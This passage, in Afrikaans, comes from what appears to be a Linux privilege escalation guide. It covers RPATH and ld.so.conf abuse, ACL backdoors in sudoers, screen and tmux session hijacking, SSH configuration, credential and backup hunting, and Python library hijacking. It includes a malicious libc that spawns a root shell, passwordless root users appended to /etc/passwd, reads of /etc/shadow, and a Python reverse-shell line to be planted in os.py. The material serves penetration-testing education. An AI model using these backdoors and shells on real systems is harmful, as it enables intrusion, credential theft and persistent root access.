Dit beteken dat die konfigurasielêers van `/etc/ld.so.conf.d/*.conf` gelees sal word. Hierdie konfigurasielêers **verwys na ander vouers** waarin daar na **biblioteke** **gesoek** sal word. Die inhoud van `/etc/ld.so.conf.d/libc.conf` is byvoorbeeld `/usr/local/lib`. **Dit beteken dat die stelsel na biblioteke binne `/usr/local/lib` sal soek**.

As ’n gebruiker om enige rede **skryftoestemmings het** vir enige van die aangeduide paaie: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, enige lêer binne `/etc/ld.so.conf.d/` of enige vouer waarna die konfigurasielêer binne `/etc/ld.so.conf.d/*.conf` verwys, kan dié gebruiker moontlik voorregte verhoog.\
Kyk op die volgende bladsy **hoe om hierdie verkeerde konfigurasie uit te buit** :


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Deur die lib na `/var/tmp/flag15/` te kopieer, sal die program dit op hierdie plek gebruik soos deur die `RPATH`-veranderlike gespesifiseer.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Skep dan ’n kwaadwillige biblioteek in `/var/tmp` met `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Vermoëns

Linux-vermoëns verskaf ’n **subset van die beskikbare root-voorregte aan ’n proses**. Dit verdeel root-**voorregte effektief in kleiner, onderskeibare eenhede**. Elkeen van hierdie eenhede kan dan onafhanklik aan prosesse toegeken word. So word die volle stel voorregte verklein, wat die risiko van uitbuiting verminder.\
Lees die volgende bladsy om **meer te wete te kom oor vermoëns en hoe om dit te misbruik**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Gidsregte

In ’n gids beteken die **“uitvoer”-bis** dat die betrokke gebruiker na die vouer kan **cd**.\
Die **“lees”-** bis beteken dat die gebruiker die **lêers** kan **lys**, en die **“skryf”-bis** beteken dat die gebruiker **lêers** kan **verwyder** en nuwe **lêers** kan skep.

## ACL’s

Toegangsbeheerlyste (ACL’s) vorm die sekondêre laag van diskresionêre regte en kan die **tradisionele ugo/rwx-regte oorheers**. Hierdie regte bied meer beheer oor toegang tot lêers of gidse deur regte aan spesifieke gebruikers wat nie die eienaars is of deel van die groep is nie, toe te staan of te weier. Hierdie vlak van **fynkorreligheid verseker meer presiese toegangsbestuur**. Meer besonderhede is [**hier**](https://linuxconfig.org/how-to-manage-acls-on-linux) beskikbaar.<sup>[[19]](#references)</sup>

**Gee** gebruiker “kali” lees- en skryftoestemming vir ’n lêer:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Haal** lêers met spesifieke ACL’s uit die stelsel:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Verborge ACL-agterdeur in sudoers-invoegingslêers

’n Algemene verkeerde konfigurasie is ’n root-eienaarslêer in `/etc/sudoers.d/` met modus `440` wat steeds via ’n ACL skryftoegang aan ’n gebruiker met lae voorregte verleen.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

As jy iets soos `user:alice:rw-` sien, kan die gebruiker ’n sudo-reël byvoeg ondanks die beperkende modusbisse:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Dit is ’n ACL-volhardings-/voorregverhogingsroete met groot impak, omdat dit maklik misgekyk word wanneer slegs `ls -l` nagegaan word.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Oop dopwerksessies

Toegang tot GNU Screen oor gebruikersgrense heen hang af van die **konfigurasie en ACL van die lopende sessie**, nie net van die weergawe nie. [GNU Screen se dokumentasie](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) meld dat dit met ondersteuning vir veelgebruikermodus gebou moet word; `multiuser on` en ’n `acladd`-toestemming of geskikte `aclchg`-toestemming laat ’n ander gebruiker toe om aan te sluit. [Die handleiding vereis ook setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) vir die sessie-opsoek oor gebruikersgrense heen. ’n Sigbare sok met root as eienaar of ’n SUID-`screen`-binêre lêer alleen bewys nie dat ’n root-dop beskikbaar is om aan te koppel nie. Bevestig dat die aktiewe sessie veelgebruikermodus gebruik, dat die huidige gebruiker effektiewe toestemming het om insette te lewer/opdragte uit te voer, en dat die dop in daardie sessie as die gebruiker met verhoogde voorregte loop voordat jy dit as ’n voorregverhoging beskou.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>skermsessies kaap

**Lys skermsessies**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![skermsessies kaap - Soketliggings (sommige stelsels stel die een as ’n simboliese skakel na die ander beskikbaar): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Koppel aan ’n sessie**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux-sessies kaap

Dit was ’n probleem met **ou tmux-weergawes**. Ek kon nie as ’n gebruiker sonder spesiale voorregte ’n tmux-sessie (v2.1) kaap wat deur root geskep is nie.

**Lys tmux-sessies**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Soketliggings (sommige stelsels stel die een as ’n simboliese skakel na die ander beskikbaar) - tmux-sessies kaap: tmux -S /tmp/dev sess ls Lys met behulp van daardie soket; jy kan ’n tmux-sessie in daardie soket begin...](<../../images/image (837).png>)

**Koppel aan ’n sessie**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Kyk na **die Valentine-boks van HTB** vir ’n voorbeeld.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Voorspelbare PRNG in Debian OpenSSL - CVE-2008-0166

Sleutels wat gedurende die historiese kwesbare tydperk met geaffekteerde Debian- of afgeleide OpenSSL-bouweergawes gegenereer is, het moontlik voorspelbare willekeurigheid; die gasheer se huidige verspreiding of gelapte OpenSSL-weergawe bepaal nie hoe ’n ouer sleutel gegenereer is nie. Kontroleer die **spesifieke sleutel** teen ’n geskikte historiese swartlys en ondersoek die herkoms daarvan. Debian se [`ssh-vulnkey`-handleiding](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) beskryf hoe om publieke sleutels en `authorized_keys` na te gaan, en [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) dokumenteer die OpenSSL-regstelling. ’n Inskrywing in ’n bevoorregte rekening se `authorized_keys` is slegs ’n moontlike roete tot voorregteverhoging as die ooreenstemmende private sleutel herwin kan word en die effektiewe SSH-beleid steeds daardie sleutel vir die rekening aanvaar; ’n swak **gasheer** -sleutel is nie op sigself ’n aanmeldbewys nie. Vervang gekompromitteerde sleutels en verwyder hul ou magtigings.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Interessante SSH-konfigurasiewaardes

- **PasswordAuthentication:** Spesifiseer of wagwoordverifikasie toegelaat word. Die verstekwaarde van OpenSSH stroomop is `yes`; verspreidingskonfigurasie kan dit oorheers.
- **PubkeyAuthentication:** Spesifiseer of verifikasie met ’n publieke sleutel toegelaat word. Die verstekwaarde is `yes`.
- **PermitEmptyPasswords**: Wanneer wagwoordverifikasie toegelaat word, spesifiseer dit of die bediener aanmelding by rekeninge met leë wagwoordstringe toelaat. Die verstekwaarde is `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Aanmeldbeheer-lêers

Hierdie lêers beïnvloed wie kan aanmeld en hoe:

- **`/etc/nologin`**: indien dit bestaan, blokkeer dit aanmeldings deur nie-root-gebruikers en vertoon dit die boodskap daarvan.
- **`/etc/securetty`**: beperk waar root kan aanmeld (TTY-toelatingslys).
- **`/etc/motd`**: aanmeldingsbanier (kan omgewings- of instandhoudingsbesonderhede uitlek).

### PermitRootLogin

Spesifiseer of root met ssh kan aanmeld. Die verstekwaarde in die stroomop-weergawe van OpenSSH is `prohibit-password`; verspreidings se konfigurasie kan dit oorheers. Moontlike waardes:

- `yes`: root kan met ’n wagwoord en private sleutel aanmeld
- `without-password` of `prohibit-password`: root kan slegs met ’n private sleutel aanmeld
- `forced-commands-only`: Root kan slegs met ’n private sleutel aanmeld, en slegs as die command-opsies gespesifiseer is
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Vertroude SSH-gebruikersertifikaatowerhede

`TrustedUserCAKeys` noem publieke sleutels wat sshd vertrou om **gebruiker** -sertifikate te onderteken. As die ooreenstemmende private CA-sleutel vir ’n gebruiker met minder voorregte leesbaar is, ondersoek wie ’n sertifikaat kan bekom en as watter rekeninghoofde dit kan verifieer. `AuthorizedPrincipalsFile` of `AuthorizedPrincipalsCommand` kan die aanvaarde name beperk; wanneer nie een van die twee opgestel is nie, moet die sertifikaat die teikenrekening se naam bevat. `PermitRootLogin prohibit-password` blokkeer wortelwagwoordstawing, maar kan steeds sertifikaatstawing toelaat. ’n Blootgestelde sleutellêerpad alleen bewys nie toegang nie: bevestig die publieke/private sleutel-paar, die effektiewe `Match`-reëls, rekeningbeleid, sleutelwagfrase, herroeping en aanvaarde handtekeningalgoritmes. Moenie private-sleutelgrepe in opsommingsuitvoer insluit nie. Sien die [OpenSSH-bedienerkonfigurasiehandleiding](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

’n Private CA-sleutel kan ook bruikbaar wees **sonder dat dit leesbaar is** vir die huidige gebruiker as ’n voorregdelegeringsreël daardie gebruiker toelaat om ’n onbeperkte [sertifikaatondertekenaar soos `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) onder die sleuteleienaar se identiteit aan te roep. Korreleer die presiese toegelate opdrag en argumente met die ondertekenaarrekening se toegang tot die sleutel, die publieke CA wat deur die effektiewe sshd-konfigurasie vertrou word, die hoofpersoon wat vir die teikenrekening aanvaar word, die sertifikaat se geldigheid en daardie rekening se aanmeldbeleid. ’n Gedelegeerde ondertekenaaropdrag of ’n vertroude CA-lêer alleen bewys nie toegang tot ’n ander rekening nie; moenie tydens passiewe opsomming ’n toetsertifikaat onderteken nie.

Vir die afsonderlike CA-vertrouenspad per rekening, sien [Verwarring oor die afbakenaar van SSH-sertifikaathoofde](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Spesifiseer lêers wat die publieke sleutels bevat wat vir gebruikerstawing gebruik kan word. Dit kan tekens soos `%h` bevat, wat deur die tuisgids vervang sal word. **Jy kan absolute paaie aandui** (wat met `/` begin) of **relatiewe paaie vanaf die gebruiker se tuisgids**. Byvoorbeeld:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Daardie konfigurasie dui aan dat as jy met die **private** sleutel van die gebruiker "**testusername**" probeer aanmeld, ssh jou sleutel se publieke sleutel sal vergelyk met dié in `/home/testusername/.ssh/authorized_keys` en `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

SSH-agent-aanstuur laat jou toe om **jou plaaslike SSH-sleutels te gebruik in plaas daarvan om sleutels te laat** (sonder wagfrases!) op jou bediener. Jy sal dus via ssh kan **spring** **na ’n gasheer** en van daar af **na ’n ander** gasheer **met** die **sleutel** wat op jou **aanvangsgasheer** geleë is.

Jy moet hierdie opsie soos volg in `$HOME/.ssh.config` stel:

```
Host example.com
  ForwardAgent yes
```

Let daarop dat as `Host` elke keer `*` is wanneer die gebruiker na ’n ander masjien oorskakel, daardie gasheer toegang tot die sleutels sal hê (wat ’n sekuriteitsprobleem is).

Die lêer `/etc/ssh_config` kan hierdie **opsies** **oorheers** en hierdie konfigurasie toelaat of weier.\
Die lêer `/etc/sshd_config` kan SSH-agent-aanstuur **toelaat** of **weier** met die sleutelwoord `AllowAgentForwarding` (die verstek is toelaat).

As jy agterkom dat Forward Agent in ’n omgewing opgestel is, lees die volgende bladsy, aangesien **jy dit dalk kan misbruik om voorregte te eskaleer**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Interessante lêers

### <span class="translation-source-anchor" id="profiles-files"></span>Profiel-lêers

Die lêer `/etc/profile` en die lêers onder `/etc/profile.d/` is **skrifte wat uitgevoer word wanneer ’n gebruiker ’n nuwe dop begin**. As jy dus **enige hiervan kan skryf of wysig, kan jy voorregte eskaleer**.

```bash
ls -l /etc/profile /etc/profile.d/
```

As ’n vreemde profield skrip gevind word, moet jy dit nagaan vir **sensitiewe besonderhede**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd-/Shadow-lêers

Afhangend van die bedryfstelsel kan die lêers `/etc/passwd` en `/etc/shadow` ’n ander naam hê, of daar kan ’n rugsteun wees. Daarom word dit aanbeveel om **almal te vind** en **te kyk of jy hulle kan lees** om te sien **of daar hashes** in die lêers is:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Soms kan jy **wagwoord-hashes** in die lêer `/etc/passwd` (of ’n ekwivalente lêer) vind.

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Skryfbare /etc/passwd

Genereer eers ’n wagwoord met een van die volgende opdragte.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Voeg dan die gebruiker `hacker` by en voeg die gegenereerde wagwoord by.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Byvoorbeeld: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Jy kan nou die opdrag `su` met `hacker:hacker` gebruik.

Jy kan ook die volgende reëls gebruik om ’n dummy-gebruiker sonder ’n wagwoord by te voeg.\
WAARSKUWING: jy kan die huidige sekuriteit van die masjien verswak.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

LET WEL: Op BSD-platforms is `/etc/passwd` geleë by `/etc/pwd.db` en `/etc/master.passwd`; ook word `/etc/shadow` hernoem na `/etc/spwd.db`.

Jy moet kyk of jy **na sommige sensitiewe lêers kan skryf**. Kan jy byvoorbeeld na ’n **dienskonfigurasielêer** skryf?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

As die masjien byvoorbeeld ’n **tomcat** -bediener gebruik en jy die **Tomcat-diens se konfigurasielêer binne /etc/systemd/ kan wysig,** kan jy die reëls wysig:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Jou agterdeur sal uitgevoer word wanneer tomcat die volgende keer begin.

### <span class="translation-source-anchor" id="check-folders"></span>Gaan vouers na

Die volgende vouers kan rugsteune of interessante inligting bevat: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Jy sal waarskynlik nie die laaste een kan lees nie, maar probeer.)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Vreemde liggings/eie lêers

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Gewysigde lêers in die afgelope minute

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite-databasislêers

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Vir leesbare toepassingsdatabasisse, ondersoek tabel- en kolomname vir gebruikersname en wagwoordhashes. Om ’n hash te vind, die wagwoord daarvan te herwin en te bewys dat dit vir ’n plaaslike rekening hergebruik word, is afsonderlike stappe; ’n generiese string van 32 heksadesimale karakters is nie genoeg om MD5 of rekeningtoegang af te lei nie.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml-lêers

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

As ’n leesbare dopgeskiedenis ’n `sudo`-opdrag bevat, gevolg deur ’n kort reël wat soos ’n wagwoord lyk, ondersoek die omliggende reëls met die hand. ’n Wagwoord wat by die gewone `sudo`-prompt ingevoer is, word nie in die dopgeskiedenis gestoor nie; ’n daaropvolgende reël is bloot moontlik per ongeluk by die dop ingevoer, en is nie bewys van ’n geldige wagwoord nie. Die `.sudo_as_admin_successful`-merker teken vorige gebruik aan, nie huidige magtiging nie.

### <span class="translation-source-anchor" id="hidden-files"></span>Versteekte lêers

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Skripte/binêre lêers in PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Weblêers**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Rugsteunkopieë**

Ondersoek leesbare lêers in rugsteungidse, asook lêers waarvan die **name** `backup` bevat: ’n argief met ’n ondeursigtige naam of ’n geënkripteerde lêeruitbreiding kan steeds ou toepassingdata blootlê. ’n Geënkripteerde argief is slegs ’n moontlike blootstellingsrisiko. Die herwinning van die wagwoord, ondersoek van die inhoud, herwinning van ’n toepassingshash en hergebruik van daardie wagwoord vir ’n Unix-rekening is afsonderlike stappe wat geverifieer moet word; ’n hash in ’n argief bewys nie dat plaaslike aanmelding moontlik is nie.

Leesbare rugsteunkopieë van virtuele masjiene verdien dieselfde ondersoek. ’n VirtualBox `.vbox`-konfigurasie kan aangehegte `.vdi`-beelde aandui en metadata oor geënkripteerde skyfsleutels bevat; [VirtualBox dokumenteer dat die geënkripteerde datasleutel in die VM-konfigurasie gestoor word](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Die konfigurasie en beeld moet albei toeganklik wees voordat ’n vanlyn skyfondersoek moontlik is. ’n Gastevolume kan sy eie [LUKS-enkripsielaag](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc) hê, waarvoor ’n aparte sleutel nodig is. Selfs ná gemagtigde dekripsie kan ou skripte of konfigurasies ’n wagwoord bevat; stel vas dat die geloofsbriewe tans vir ’n gasheerrekening geldig is en dat die rekening se effektiewe `sudo`-beleid ’n bevoorregte opdrag toelaat voordat dit plaaslike voorregte-escalasie genoem word. Inventariseer paaie en toestemmings sonder om beelde tydens passiewe enumerasie te kopieer, te dekripteer of te monteer.

Wanneer jy ’n leesbare argief ondersoek, lys eers die name van die lede voordat jy enigiets uitpak: versteekte verifikasielêers, materiaal met herstelkodes of SSH-sleutels kan teenwoordig wees, selfs al is die aktiewe kopieë beskerm. Lêername dui net op ’n moontlike leidraad; verifieer die materiaal en enige hergebruik van rekeninge afsonderlik.

Gee voorkeur aan **leesbare argiewe wat deur ’n ander gebruiker besit word** in rugsteungidse, veral argiewe wat deur root besit word en dié waartoe toegang deur groeplidmaatskap verkry kan word. ’n Ou argief kan ’n konfigurasie of ’n geheime verifikasiewaarde bevat, selfs wanneer die aktiewe kopie beskerm is. Vir ’n plaaslike rugsteun-UI soos [Backrest](https://garethgeorge.github.io/backrest/), kyk na die diens se effektiewe rekening en of ’n gebruiker met minder voorregte die konfigurasie kan lees of by die UI kan aanmeld. Die diens se [hake](https://garethgeorge.github.io/backrest/docs/hooks) en [restic-opdragkoppelvlak](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) kan met die lêer- en opdragvoorregte van die daemon werk; ’n Loopback-luisteraar alleen bepaal nie die impak nie. Backrest se `passwordBcrypt` is ’n base64-gekodeerde bcrypt-hash in sy [stawingskode](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), nie ’n gewone tekswagwoord nie. Bevestig die diens se identiteit, bruikbare aanmeldbewyse en toegang tot die betrokke plan of bewaarplek voordat jy ’n blootgestelde argief of gebruikerskoppelvlak as ’n voorreggrens beskou.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Bekende lêers wat wagwoorde bevat

Lees die kode van [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); dit soek na **verskeie moontlike lêers wat wagwoorde kan bevat**.\
**Nog ’n interessante hulpmiddel** wat jy hiervoor kan gebruik, is: [**LaZagne**](https://github.com/AlessandroZ/LaZagne), ’n oopbron-toepassing wat gebruik word om talle wagwoorde te herwin wat op ’n plaaslike rekenaar vir Windows, Linux en Mac gestoor is.

As `/etc/guacamole/guacamole.properties` leesbaar is, gaan die instellings vir databasisverbindings na: `mysql-*`, `postgresql-*` of `sqlserver-*`. Waar die rekening gemagtig is om die Guacamole JDBC-tabelle te lees, kan `guacamole_connection_parameter` gestoorde SSH-waardes bevat vir `username`, `password`, `private-key` of `passphrase`. Begin met die verbinding-ID’s en parametername en ondersoek dan slegs relevante rye; ’n gestoorde waarde kan ’n dinamiese tekenreeks of ’n kluisverwysing wees, eerder as ’n herbruikbare geheim. Sien die [Guacamole JDBC-skema](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) en [SSH-verbindingsparameters](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

Die [pswm-wagwoordbestuurder](https://github.com/Julynx/pswm#usage) stoor by verstek ’n geënkripteerde kluis by `~/.local/share/pswm/pswm`. As ’n ander gebruiker se kluis sigbaar is, kontroleer die eienaarskap daarvan en of jou rekening dit werklik kan lees. Die kluispad alleen verklap nie aanmeldbewyse nie; om die hoofwagwoord te herwin, ’n herbruikbare rekeningwagwoord te vind en die rekening se voorregte te bevestig, is afsonderlike stappe.

[Passpie se verstekdatabasis](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) is `~/.passpie/`, met ’n `.keys`-sleutelhanger en geënkripteerde `.pass`-aanmeldbewyslêers onder groepgidse. ’n Sigbare databasisgids is slegs ’n leidraad na ’n pad: bevestig toegang tot die sleutel en die betrokke geënkripteerde inskrywing, enige vereiste hoofwagfrase, en of ’n herwonne aanmeldbewys aan ’n rekening met meer voorregte behoort. Passpie ondersteun ook [pasgemaakte databasispaadjies](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), dus is die verstekpad nie volledig nie. Outomatiese enumerasie behoort metadata te lys sonder om aanmeldbewyse uit te voer of sleutelmateriaal te druk.

### <span class="translation-source-anchor" id="logs"></span>Logboeke

As jy logs kan lees, kan jy dalk **interessante/vertroulike inligting daarin vind**. Hoe vreemder die log, hoe interessanter sal dit waarskynlik wees.\
Ook kan sommige "**sleg**" gekonfigureerde (met ’n agterdeur?) **ouditlogs** jou moontlik toelaat om **wagwoorde op te teken** in ouditlogs, soos in hierdie plasing verduidelik: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Om **logs te lees, sal die groep** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) baie nuttig wees.

### <span class="translation-source-anchor" id="shell-files"></span>Doplêers

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Algemene aanmeldbewyssoektog/regex

Jy moet ook soek na lêers wat die woord "**wagwoord**" in hul **naam** of in die **inhoud** bevat, en ook vir IP-adresse en e-posadresse in logs, of hash-reguliere uitdrukkings.\
Ek gaan nie hier verduidelik hoe om al hierdie dinge te doen nie, maar as jy belangstel, kan jy die laaste kontroles nagaan wat [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) uitvoer.

## <span class="translation-source-anchor" id="writable-files"></span>Skryfbare lêers

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Python-biblioteekkaping

As jy weet **waar** ’n Python-skrip uitgevoer gaan word en jy **in daardie vouer kan skryf** , of **Python-biblioteke kan wysig**, kan jy die OS-biblioteek wysig en dit met ’n agterdeur besmet (as jy kan skryf waar die Python-skrip uitgevoer gaan word, kopieer en plak die os.py-biblioteek daar).

Om **’n agterdeur in die biblioteek te plaas** , voeg eenvoudig die volgende reël aan die einde van die os.py-biblioteek by (verander IP en PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Skryfbare `.pth` wat deur `site.addsitedir()` verwerk word

Moenie `site.addsitedir(DIR)` as gelykstaande aan `sys.path.append(DIR)` beskou nie. Dit verwerk ook elke `*.pth`-lêer in `DIR`. ’n Reël wat met `import` gevolg deur ’n spasie of tab begin, word as Python-kode uitgevoer. Padreëls word eerder relatief tot die werf-gids opgelos en slegs bygevoeg as hulle bestaan.<sup>[[38]](#references)</sup>

